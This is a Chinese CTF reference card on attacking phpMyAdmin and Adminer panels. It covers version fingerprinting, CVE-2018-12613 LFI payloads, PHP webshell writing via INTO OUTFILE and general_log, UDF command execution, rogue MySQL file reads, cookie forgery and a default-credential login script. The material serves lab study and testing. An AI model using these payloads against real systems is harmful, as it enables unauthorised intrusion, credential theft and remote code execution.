---
title: "CTF Web - phpMyAdmin 与 Adminer 攻击面"
categories: ["web"]
topics:
  - "版本指纹与暴露路径（README/ChangeLog/doc）"
  - "空口令、弱口令与 blowfish_secret cookie 伪造"
  - "SQL 到文件写马：INTO OUTFILE 与 general_log"
  - "phpMyAdmin setup 目录与 target LFI"
  - "Adminer 单文件特性与 SSRF/rogue MySQL"
signals:
  - "路径 `/phpmyadmin/`、`/pma/`、`/sql.php` 返回 phpMyAdmin 登录页"
  - "登录页页脚或 `/README` 首行出现 `Version 4.8.1` 一类版本号"
  - "`/setup/index.php` 返回 200 且页面含 `Add server` 表单"
  - "`/config.inc.php`、`/config.inc.php.bak` 可直接下载且含 `$cfg['blowfish_secret']`"
  - "Set-Cookie 出现 `pmaAuth-1`、`pma_lang`、`phpMyAdmin=` 等特征 cookie"
  - "单文件 `/adminer.php` 返回含 `auth[server]`、`auth[driver]` 字段的登录表单"
  - "Adminer 登录页右上角显示版本号（如 `4.8.1`）与数据库驱动下拉框"
  - "登录后页面出现 `Server:`、`Database server`、`SQL` 选项卡与 `pma_token` 隐藏域"
load_when: "扫描到 phpMyAdmin/Adminer 路径、拿到面板但不确定版本与利用面、需要从面板走到 SQL 写文件或 OS 命令执行时加载本文"
---

# CTF Web - phpMyAdmin 与 Adminer 攻击面

> **适用版本**：phpMyAdmin 4.0–5.2（4.8.0/4.8.1 的 `target` LFI 单列）、Adminer 4.x 单文件发行版；后端以 MySQL 5.7/8.0 与 MariaDB 10.x 为主
> **最后更新**：2026-12-13
> **覆盖**：版本与路径指纹、认证面（空口令/cookie 伪造）、SQL 写文件与 UDF、phpMyAdmin setup 与 target LFI、Adminer SSRF 与 rogue MySQL
> **参考**：phpMyAdmin 官方安全公告、phpMyAdmin 文档、Adminer 官网、MySQL 8.0 参考手册、NVD

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- **判据 1**：`/phpmyadmin/` 返回登录页且页脚带 `Version 4.8.1` → 锁定 4.8.x，优先验证 `index.php?target=db_sql.php%253f/...` 的 LFI 与默认弱口令两条线。
- **判据 2**：`/README` 可下载且首行是 `phpMyAdmin - Readme` 加版本号 → 比页面页脚更准，还能看出打包方式（官方 tar 包与发行版目录结构不同）。
- **判据 3**：`/ChangeLog`、`/doc/html/index.html` 同时存在 → 4.x 的完整发行包，`doc/` 目录本身也可能成为信息泄露点。
- **判据 4**：`/setup/index.php` 返回 200 且出现 `Add server` 表单 → setup 未删除，可写 `config.inc.php`，这是从"能访问"升级到"能连任意 MySQL"的关键。
- **判据 5**：`/config.inc.php.bak`、`/config.inc.php~`、`/config/config.inc.php` 任一可下载 → 直接拿到 DB 账号、`blowfish_secret`、`AllowNoPassword` 等全部配置。
- **判据 6**：登录页只有用户名/密码、没有 Server 输入框 → `auth_type=cookie`，凭据以 `pmaAuth-1` 形式加密存 cookie，`blowfish_secret` 已知即可伪造。
- **判据 7**：登录页出现 Server 输入框 → `AllowArbitraryServer=true`，可填任意 host:port，用于内网 MySQL 探测或指向恶意 MySQL。
- **判据 8**：`root` 空密码直接进面板 → `AllowNoPassword` 打开且 root 未设密码，接着看 `SELECT @@secure_file_priv` 决定写文件路线。
- **判据 9**：单文件 `/adminer.php` 返回 `auth[driver]` 下拉 → Adminer，无内置账号体系，`server` 与 `driver` 都可由客户端指定，先测 SSRF 与弱口令。
- **判据 10**：Adminer 页面右上角显示 `4.8.1` 一类版本 → 4.7.x 及更早的 `server`/`driver` 组合有未授权 SSRF 面，4.8.x 收紧了回显但仍可探内网端口。

看到上述信号后的分支决策：

- 有 `/setup/` 且可写 → 先写 `config.inc.php` 把 `host` 指向自己的 MySQL，再走 rogue server 读文件。
- 有 `config.inc.php` 泄露 → 直接解密/伪造 `pmaAuth-1`，或用里面的账号登录，跳过爆破。
- 能登录且 `FILE` 权限在 → `SELECT ... INTO OUTFILE` 写 webshell，先 `SELECT @@secure_file_priv` 确认目录。
- 能登录但无 `FILE` 权限 → 看是否有 `SUPER`/`SYSTEM_VARIABLES_ADMIN`，走 `general_log` 写马。
- 4.8.0/4.8.1 且能登录 → 试 `target` LFI，包含 session 文件或 `general_log` 落地的文件。
- 只有 Adminer → 先试 `root` 空口令/弱口令，再试 `server` 指向内网 3306 做端口探测。

按序补测，命中即止：

1. `curl -s http://t/phpmyadmin/README | head -5` 与 `/ChangeLog`，确认版本。
2. `curl -sI http://t/phpmyadmin/setup/index.php`，看是否 200 且可写配置。
3. `curl -s http://t/phpmyadmin/config.inc.php.bak`，看是否泄露配置。
4. `mysql -h t -uroot -p''` 或用面板试 `root` 空口令/`root:root`。
5. 登入后 `SELECT @@version, @@secure_file_priv, @@plugin_dir`，决定写文件还是 UDF。
6. `curl -s 'http://t/phpmyadmin/index.php?target=db_sql.php%253f/../../../../etc/passwd'`，确认 LFI 是否可达。

## 核心知识点

### 1. 版本与暴露路径指纹

- phpMyAdmin 的稳定指纹：`/README`（首行含版本）、`/ChangeLog`、`/doc/html/index.html`、`/js/messages.php`、`/themes/pmahomme/css/theme.css`、`/phpmyadmin.css.php`、`/favicon.ico`。
- 目录别名很多：`/phpmyadmin/`、`/pma/`、`/phpMyAdmin/`、`/mysql/`、`/dbadmin/`，CTF 镜像常改名为 `/admin/`，要靠页面特征而不是路径判断。
- 页面特征：`<title>phpMyAdmin</title>`、登录表单的 `pma_username`/`pma_password`/`pma_servername` 字段、隐藏域 `token`、`set_session` 参数。
- Cookie 特征：`pma_lang`、`pma_collation_connection`、`pmaUser-1`、`pmaAuth-1`、`phpMyAdmin=`，其中 `pmaAuth-1` 只在 cookie 认证且勾选记住时出现。
- 5.x 的目录结构变化：`libraries/` 仍在、`vendor/` 出现、`setup/` 被精简、路由改为 `?route=/sql` 形式，老的 `sql.php?db=` 仍兼容。
- `phpMyAdmin` 的 `js/messages.php` 会返回 JS 语言包，可用来确认服务端确实在跑 PHP 而不是静态镜像站。
- Adminer 的指纹：单文件 `adminer.php`（4.x 约 400–500 KB）、登录表单字段 `auth[driver]`/`auth[server]`/`auth[username]`/`auth[password]`/`auth[db]`、右上角版本号链接到 `adminer.org`。
- Adminer 的 `adminer.css` 存在与否可判断是否自定义主题；`editor.php` 是它的外部编辑器，配置文件常叫 `adminer/includes/`。
- 目录爆破字典要包含：`README`、`ChangeLog`、`LICENSE`、`doc/`、`setup/`、`config.inc.php`、`config.sample.inc.php`、`sql.php`、`import.php`、`export.php`、`server_databases.php`、`adminer.php`。
- 版本判定优先级：`/README` > `/ChangeLog` > 页脚文本 > 静态资源哈希；`CHANGELOG` 里最后一个版本号就是当前版本。

### 2. 认证面：空口令、弱口令与 cookie 伪造

- `$cfg['Servers'][$i]['AllowNoPassword'] = true` 时允许空密码登录，CTF 镜像常为方便直接打开，配合 root 空口令即是"零凭据进面板"。
- 常见口令组合：`root:root`、`root:toor`、`root:123456`、`root:`（空）、`pma:pma`、`test:test`、`admin:admin`。
- `auth_type = 'cookie'` 时，登录凭据不以明文存 session，而是加密进 `pmaAuth-1` cookie；密钥来自 `$cfg['blowfish_secret']`（建议 32 字节）。
- `blowfish_secret` 为空时页面会提示 `The secret passphrase in configuration (blowfish_secret) is too short`，此时 cookie 认证不可靠，等于给了伪造空间。
- 拿到 `config.inc.php` 里的 `blowfish_secret` 后，可离线构造 `pmaAuth-1`：明文是序列化的 user/password 数组，加密后 base64 放进 cookie，服务端解密即认。
- 4.x 用 mcrypt、5.x 用 phpseclib 做对称加密，PHP 7.2 移除 mcrypt 后老版本需要兼容层，这个差异会影响伪造脚本的选型。
- `auth_type = 'config'` 时登录页根本不出现，直接进面板；说明账号密码硬编码在 `config.inc.php`，读配置即拿库权限。
- phpMyAdmin 自己的 session 里存 `PMA_token`、`userconfig`、`tmp_*`；`pma_lang` cookie 参与语言文件选择，历史上有过包含类问题。
- Adminer 没有账号体系，`auth[username]` 就是 MySQL 账号；空密码 root 同样直接进。
- Adminer 的 `auth[server]` 完全由客户端指定，设计上就允许连任意主机，这是 SSRF 与内网探测的根源。
- 登出只销毁当前 `PMA_token`，`pmaAuth-1` 在 `LoginCookieValidity` 有效期内仍可复用，凭据泄露后换 token 不影响。

### 3. 从 SQL 到文件系统

| 手法 | 前置权限/配置 | 关键语句 | 主要限制 |
| --- | --- | --- | --- |
| `INTO OUTFILE` | `FILE` + `secure_file_priv` 允许 + 目录可写 | `SELECT '<?php ...?>' INTO OUTFILE '/var/www/html/x.php'` | 文件不能已存在；受 `secure_file_priv` 约束 |
| `INTO DUMPFILE` | 同上 | `SELECT 0x3c3f706870... INTO DUMPFILE '/path/x.php'` | 只写单行、无转义，适合二进制 |
| `general_log` | `SUPER`/`SYSTEM_VARIABLES_ADMIN` | `SET GLOBAL general_log_file='/var/www/html/x.php'; SET GLOBAL general_log=ON;` | 日志会混入连接信息，需用 `<?php` 起始 |
| `slow_query_log` | 同上 | `SET GLOBAL slow_query_log_file=...; SET long_query_time=0;` | 需要能触发慢查询 |
| UDF | `FILE` + `plugin_dir` 可写 | `CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys.so'` | 需先把 `.so` 写进 `plugin_dir` |
| `LOAD_FILE` | `FILE` + `secure_file_priv` 允许 | `SELECT LOAD_FILE('/etc/passwd')` | 文件需可读且不超 `max_allowed_packet` |
| crontab | root + `FILE` + `/etc/cron.d` 可写 | `SELECT '...' INTO OUTFILE '/etc/cron.d/x'` | 容器外才常见，且需 cron 在跑 |

- 先查三件事：`SELECT @@version, @@secure_file_priv, @@plugin_dir;`，再查 `SELECT @@datadir, @@basedir;` 推断 docroot。
- MySQL 8 的 `secure_file_priv` 在发行版打包里常见 `/var/lib/mysql-files/`，源码/容器镜像可能是空串（不限制），差别直接决定能否 `OUTFILE`。
- MySQL 8 默认 `local_infile=OFF`，客户端 `LOAD DATA LOCAL` 被服务端拒绝；这条同时影响 rogue MySQL 读文件的方向。
- `general_log` 默认关闭，`general_log_file` 默认在 datadir 下；改成 web 目录需要写权限与变量权限，两者缺一不可。
- `INTO OUTFILE` 不能覆盖已存在文件，先 `SELECT LOAD_FILE('/path/x.php')` 确认不存在，或换文件名。
- 写马路径候选：`/var/www/html/`、`/app/public/`、`/usr/share/nginx/html/`、`/var/www/html/public/`；不知道时用 `LOAD_FILE('/proc/self/cmdline')`、`@@basedir` 猜。
- UDF 在 MySQL 8 仍可用，但 `plugin_dir` 通常 root 可写、mysql 用户不可写，需要 `FILE` 把 `.so` 落进去。
- MariaDB 的 `general_log`、`secure_file_priv` 行为与 MySQL 接近，但 `CREATE FUNCTION` 的 SONAME 查找路径略有差异。

```sql
-- 登录面板后按顺序确认能力，再决定写文件还是走日志
SELECT @@version, @@version_compile_os, @@secure_file_priv, @@plugin_dir;
SELECT @@datadir, @@basedir, @@general_log, @@general_log_file;
SELECT LOAD_FILE('/etc/passwd') LIMIT 1;
SELECT '<?php system($_GET["c"]);?>' INTO OUTFILE '/var/www/html/sh.php';
```

### 4. phpMyAdmin 特有面：setup、target LFI、任意服务器

- `/setup/` 是安装向导，4.x 默认随包发布；若 `config/` 目录可写，它能把表单内容直接写成 `config.inc.php`。
- setup 里可改的关键项：`$cfg['Servers'][$i]['host']`、`['user']`、`['password']`、`$cfg['AllowArbitraryServer']`，改完等于把面板指向攻击者的 MySQL。
- 若 `config/` 不可写，setup 会提示"请手动复制以下内容"，此时只泄露配置模板，不能直接接管。
- CVE-2018-12613（4.8.0/4.8.1）：`index.php?target=` 经过一次解码后进入 `include`，用 `%253f` 二次编码可绕过白名单校验。
- 典型 payload：`/phpmyadmin/index.php?target=db_sql.php%253f/../../../../../../etc/passwd`，返回体直接是文件内容。
- 利用前提是能拿到可用会话（弱口令/空口令最常见），少数镜像未认证即可命中；以 `target=...` 返回 200 且 body 含 `/etc/passwd` 内容为准。
- LFI 拿到 RCE 需要"可包含的 PHP 内容"：会话文件（配合 `PHP_SESSION_UPLOAD_PROGRESS`，见 `web-php-session-upload-progress`）、`general_log` 写出的文件、或上传的 SQL 文件。
- 4.8.2 修复后 `checkPageValidity()` 增加了对 `?`/`#` 的处理，同样的双编码不再生效，这也是版本判定的一部分。
- `AllowArbitraryServer=true` 时登录页多出 Server 输入框，可填任意 `host:port`，用来扫内网 3306 或指向恶意 MySQL。
- 恶意 MySQL 服务端可向客户端索要本地文件（`LOAD DATA LOCAL INFILE` 的客户端侧），前提是 PHP 的 `mysqli.allow_local_infile=On`。
- 5.x 移除了部分 `setup/` 脚本，但 `README`、`doc/`、`vendor/` 仍在，指纹与信息泄露面不变。

```bash
# 版本
curl -s http://t/phpmyadmin/README | head -3
# setup 是否可用
curl -s -o /dev/null -w '%{http_code}\n' http://t/phpmyadmin/setup/index.php
# 4.8.0/4.8.1 的 target LFI（登录后带 Cookie）
curl -s -b 'PHPSESSID=xxx' \
  'http://t/phpmyadmin/index.php?target=db_sql.php%253f/../../../../../../etc/passwd' | head
```

### 5. Adminer 单文件的攻击面

- Adminer 是一个几百 KB 的 PHP 单文件，无安装、无配置、无 session，上传即用；鉴权完全等于数据库鉴权。
- 登录表单的 `auth[driver]` 支持 `server`（MySQL）、`pgsql`、`sqlite`、`oracle`、`mssql` 等，切换驱动会改变连接行为与报错文案。
- `auth[server]` 由客户端指定，Adminer 会直连该 `host:port`，因此可以拿它做内网 MySQL 端口探测（开放/拒绝的报错不同）。
- 4.7.x 及更早版本在非 MySQL 驱动下会把内网响应片段带进错误页，形成可回显的 SSRF；4.8.x 收紧了错误文案，但仍可做端口探测。
- 登录后的 `SQL command` 页面等价任意 SQL 执行，写马/UDF/日志三条路与 phpMyAdmin 完全一致。
- Adminer 作为 MySQL 客户端时，若服务端发起 `LOAD DATA LOCAL INFILE`，客户端会读取本地文件发送过去；受 `mysqli.allow_local_infile` 与 `local_infile` 双开关限制。
- 直接下载 `adminer.php` 源码（备份为 `.txt`/`.bak` 时）可读出内置版本号与是否带插件，比页面猜版本准。
- `adminer.css`、`editor.php` 同时存在通常意味着完整源码包被解压到 web 目录，可能连带泄露 `.git` 或备份。
- Adminer 没有 CSRF token 防护（单文件设计），登录后若被诱导访问恶意页面，可能被借用会话执行 SQL。
- 单文件特性也意味着它常被当作"上传后的工具箱"：拿到 webshell 后传一个 `adminer.php` 直接连库，省去命令行客户端。

### 6. 从面板到 OS 命令的路径矩阵

- 路径 A（最常用）：登录 → `SELECT ... INTO OUTFILE` 写 webshell → 访问 URL → 命令执行。
- 路径 B：登录 → 开 `general_log` 并把 `general_log_file` 指向 web 目录 → 随便执行一条带 payload 的查询 → 访问日志文件。
- 路径 C：登录 → 把 `lib_mysqludf_sys.so` 写进 `plugin_dir` → `CREATE FUNCTION sys_eval` → `SELECT sys_eval('id')`。
- 路径 D：setup 可写 → 把 host 指向恶意 MySQL → rogue server 索要 `config.inc.php` 或私钥 → 从文件读取升级为登录主机。
- 路径 E：4.8.0/4.8.1 的 `target` LFI → 包含会话文件/日志文件 → RCE。
- 路径 F：`LOAD_FILE('/proc/self/environ')`、`LOAD_FILE('/root/.ssh/id_rsa')` 直接读敏感文件，跳过写马。
- 每条路径的前置条件不同：A 要 `FILE` + 可写 docroot，B 要变量权限，C 要 `plugin_dir` 可写，D 要 setup 可写 + 客户端允许 local infile。
- 判定顺序建议：先 `SELECT` 探权限，再选路径；能读 flag 就别急着写马，写文件会留下痕迹且可能触发 WAF。

## 攻击链与解题流程

### Step 1 指纹与暴露面

**目的**：确认产品、版本、可用路径，决定走 LFI、弱口令还是 setup。
**命令**：`curl -s http://t/phpmyadmin/README | head -3; curl -s -o /dev/null -w '%{http_code}\n' http://t/phpmyadmin/setup/index.php; curl -s http://t/adminer.php | grep -o 'auth\[driver\]'`
**失败分支**：README 404 → 换 `/ChangeLog`、页脚、`/doc/html/index.html`；面板路径未知 → 用字典跑 `phpmyadmin, pma, adminer, db, mysql, sql`。

### Step 2 拿到一个可用会话

**目的**：进入面板，拿到 SQL 执行能力。
**命令**：`curl -s -c c.txt -d 'pma_username=root&pma_password=&server=1&target=index.php' http://t/phpmyadmin/index.php`，或对 Adminer 直接 `curl -s -d 'auth[driver]=server&auth[server]=127.0.0.1&auth[username]=root&auth[password]=' http://t/adminer.php`
**失败分支**：登录失败 → 试弱口令表与 `config.inc.php` 泄露的账号；`AllowNoPassword` 关闭 → 转 setup 写配置或 cookie 伪造；Adminer 被禁 → 换 phpMyAdmin 路径。

### Step 3 探数据库能力

**目的**：确定 `FILE` 权限、`secure_file_priv`、`plugin_dir`，选写文件还是读文件。
**命令**：`SELECT @@version, @@secure_file_priv, @@plugin_dir, @@datadir;` 与 `SELECT LOAD_FILE('/etc/passwd');`
**失败分支**：`secure_file_priv` 指向受限目录 → 放弃 OUTFILE，走 `general_log`；`FILE` 权限没有 → 只做 `SELECT` 读数据，或改用 LFI 读文件。

### Step 4 落地 webshell

**目的**：把 PHP 代码写到可访问目录并验证执行。
**命令**：`SELECT '<?php system($_GET["c"]);?>' INTO OUTFILE '/var/www/html/sh.php';` 然后 `curl 'http://t/sh.php?c=id'`
**失败分支**：`File exists` → 换文件名；`Can't create/write` → 目录不可写或 AppArmor 限制，改 `general_log`；写进去但 403 → 路径不在 docroot，用 `@@basedir` 重新定位。

### Step 5 提权与取证

**目的**：从 web 用户扩到系统权限，或确认已到边界。
**命令**：`SELECT sys_eval('id');`（UDF 路线）或 `cat /etc/passwd; sudo -l`（webshell 路线）
**失败分支**：UDF 建不起来 → `plugin_dir` 不可写，改计划任务/`/etc/cron.d`；无出网 → 从 `LOAD_FILE` 读配置里的数据库口令横向；全不通则记录"面板到文件读取"的边界。

## 常见变体与绕过

- **4.8.1 target LFI**：`%253f` 双编码绕过白名单；判据是响应体出现 `/etc/passwd` 的 `root:x:0:0`。
- **setup 未删**：写入 `config.inc.php` 改 `host`；判据是登录页随后出现 Server 输入框或直接连上你的 MySQL。
- **blowfish_secret 泄露**：伪造 `pmaAuth-1`；判据是带着伪造 cookie 直接进入面板而不经过登录表单。
- **root 空口令**：`AllowNoPassword=true`；判据是空密码 POST 后返回面板首页而非登录页。
- **general_log 写马**：无需 `OUTFILE` 的目录限制；判据是日志文件里出现完整 `<?php` 且访问可执行。
- **UDF 提权**：`CREATE FUNCTION ... SONAME`；判据是 `SELECT sys_eval('id')` 返回 `uid=`。
- **Adminer SSRF**：`server` 指向内网 `host:port`；判据是不同端口的报错文案与响应时间差异。
- **rogue MySQL 读文件**：恶意服务端索要 `LOAD DATA LOCAL`；判据是攻击端收到客户端发来的文件内容。
- **Adminer 源码泄露**：备份成 `adminer.php.bak`；判据是直接下载到 PHP 源码并读出内置版本常量。
- **5.x route 路由**：`?route=/sql` 取代老 `sql.php`；判据是 `sql.php` 404 而 `?route=/sql` 200。
- **配置备份**：`config.inc.php.bak`/`~`/`.swp`；判据是下载到含 `$cfg['Servers']` 的明文。
- **MySQL 8 认证插件**：`caching_sha2_password` 导致老客户端连不上；判据是 `The server requested authentication method unknown to the client`。

## 工具与脚本模板

1. `curl -s http://t/phpmyadmin/README | head -5` — 最快版本判定，优先于任何爆破。
2. `ffuf -u http://t/FUZZ -w pma.txt -mc 200,302` — 跑 phpMyAdmin/Adminer 路径字典，注意区分登录页与静态资源。
3. `curl -s 'http://t/phpmyadmin/index.php?target=db_sql.php%253f/../../../../etc/passwd'` — 4.8.x LFI 一键验证。
4. `mysql -h t -P 3306 -uroot -p''` — 面板之外直连，确认是否限制来源 IP。
5. `sqlmap -u 'http://t/sql.php?id=1' --os-shell` — 已知注入点时自动化 UDF/OUTFILE，先确认 `FILE` 权限再用。
6. `searchsploit phpmyadmin 4.8` — 本地漏洞库对照，注意甄别不可用的 PoC。
7. `nuclei -u http://t -t http/technologies/phpmyadmin-detect.yaml` — 指纹类模板，适合批量资产。
8. `python3 rogue_mysql.py`（Rogue-MySql-Server）— 伪造 MySQL 服务端，读取连接方本地文件。
9. `Burp Suite` Repeater — 手工改 `target` 参数与 multipart，观察 `Set-Cookie` 与跳转。
10. `curl -c c.txt -b c.txt -L -d 'pma_username=root&pma_password=root&server=1' http://t/phpmyadmin/index.php` — 保持会话做后续 SQL 页操作。
11. `docker run --rm -p8080:80 phpmyadmin:4.8.1` — 本地复现 target LFI 与配置差异。
12. `curl -s http://t/adminer.php?server=10.0.0.5:3306` — Adminer 的 SSRF/端口探测入口，观察报错与延时。

```python
#!/usr/bin/env python3
# 依赖：requests。用途：指纹 -> 弱口令 -> 探权限 -> 尝试 OUTFILE 写马（只做检测，不落文件时打印原因）
import requests

BASE = "http://127.0.0.1/phpmyadmin/"
CREDS = [("root", ""), ("root", "root"), ("root", "toor"), ("pma", "pma")]

def version():
    for p in ("README", "ChangeLog", "doc/html/index.html"):
        r = requests.get(BASE + p, timeout=5)
        if r.status_code == 200:
            print(f"[+] {p}: {r.text.splitlines()[0][:80]}")

def login(user, pwd):
    s = requests.Session()
    r = s.post(BASE + "index.php", data={
        "pma_username": user, "pma_password": pwd, "server": "1", "target": "index.php"}, timeout=5)
    return s if "pma_token" in r.text or "Server:" in r.text else None

def probe(s):
    q = "SELECT @@version, @@secure_file_priv, @@plugin_dir"
    r = s.post(BASE + "import.php", data={"sql_query": q, "server": "1"}, timeout=10)
    print("[*] probe:", r.status_code, len(r.text))

version()
for u, p in CREDS:
    s = login(u, p)
    if s:
        print(f"[+] login {u}:{p!r}")
        probe(s)
        break
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `README` 404 但登录页明显是 phpMyAdmin | 发行版删了文档或改了别名 | 用页脚版本、`/js/messages.php`、cookie 名交叉确认 |
| `target` LFI 返回登录页 HTML | 未认证或会话失效 | 先登录拿 cookie，再带 `-b` 重放 |
| `INTO OUTFILE` 报 `secure_file_priv` 限制 | MySQL 把可写目录限制在 `mysql-files` | 改 `general_log`，或先 `LOAD_FILE` 读 flag 收工 |
| `OUTFILE` 报 `File exists` | 目标文件已存在 | 换文件名，或先 `LOAD_FILE` 确认再删 |
| 写入成功但访问 404/403 | 路径不在 docroot 或权限不对 | 用 `@@basedir`、`/proc/self/cmdline` 定位真实站点目录 |
| 4.8.1 的 `target` 没反应 | 已打补丁（4.8.2+）或 WAF 拦 `%253f` | 换大小写编码、二次编码变体，或改用弱口令 + SQL 写文件 |
| Adminer 连不上 MySQL 8 | `caching_sha2_password` 不被老客户端支持 | 面板换 phpMyAdmin，或让目标改 `mysql_native_password` |
| `pmaAuth-1` 伪造后仍跳登录 | `blowfish_secret` 猜错或 `LoginCookieValidity` 过期 | 从 `config.inc.php` 取真实 secret，检查时间戳 |
| rogue MySQL 拿不到文件 | `mysqli.allow_local_infile=Off` | 改走 setup 写配置或 SQL 读文件路线 |

验证：

- 验证：`/README` 首行的版本号与页脚一致，才能锁定 CVE 边界；只凭页脚可能被主题改写。
- 验证：`target` LFI 必须以响应体出现目标文件内容为证据，302 到登录页不算。
- 验证：`OUTFILE` 写马后必须能用 `?c=id` 拿到 `uid=`，写进去 200 但无输出要怀疑 `disable_functions`。
- 验证：`general_log` 路线要看到日志文件里完整的 `<?php` 片段，且 `general_log` 变量确为 ON。
- 验证：cookie 伪造要以"跳过登录表单直接进面板"为证据，仅 `pmaAuth-1` 存在不算。

## 进阶方向

1. 在 4.8.1 与 4.8.2 上对照 `checkPageValidity()` 的实现差异，找出补丁后仍可用的编码组合。
2. 复现 phpMyAdmin 5.x 的 `route` 路由与 `target` 参数的继承关系，验证老 payload 在新版本是否仍有等价入口。
3. 研究 `pmaAuth-1` 在 mcrypt/phpseclib 两个时代的加密参数差异，写出跨版本的解密脚本。
4. 系统梳理 MySQL 8 下 `general_log` 的写入权限模型（`SYSTEM_VARIABLES_ADMIN` 与 `SUPER` 的差别），给出最小权限复现。
5. 用 Rogue-MySql-Server 实测 `mysqli.allow_local_infile` 与 `local_infile` 四个组合下的文件读取能力。
6. Adminer 各驱动的 SSRF 回显差异：对比 4.6/4.7/4.8 在 `server` 指向内网时的错误文案与耗时。
7. 面板类应用的检测对抗：登录失败日志、`pma_token` 轮换、`LoginCookieValidity` 缩短对自动化脚本的影响。

## 参考来源

- phpMyAdmin 官方安全公告列表，https://www.phpmyadmin.net/security/ （访问于 2026-12-13）
- phpMyAdmin 官方文档，https://www.phpmyadmin.net/docs/ （访问于 2026-12-13）
- phpMyAdmin 源码仓库，https://github.com/phpmyadmin/phpmyadmin （访问于 2026-12-13）
- NVD：CVE-2018-12613（phpMyAdmin 4.8.0/4.8.1 本地文件包含），https://nvd.nist.gov/vuln/detail/CVE-2018-12613 （访问于 2026-12-13）
- Adminer 官方网站，https://www.adminer.org/ （访问于 2026-12-13）
- Adminer 源码仓库，https://github.com/vrana/adminer （访问于 2026-12-13）
- MySQL 8.0 参考手册：secure_file_priv，https://dev.mysql.com/doc/refman/8.0/en/server-system-variables.html （访问于 2026-12-13）
- Rogue-MySql-Server（伪造 MySQL 服务端读取客户端文件），https://github.com/allyshka/Rogue-MySql-Server （访问于 2026-12-13）
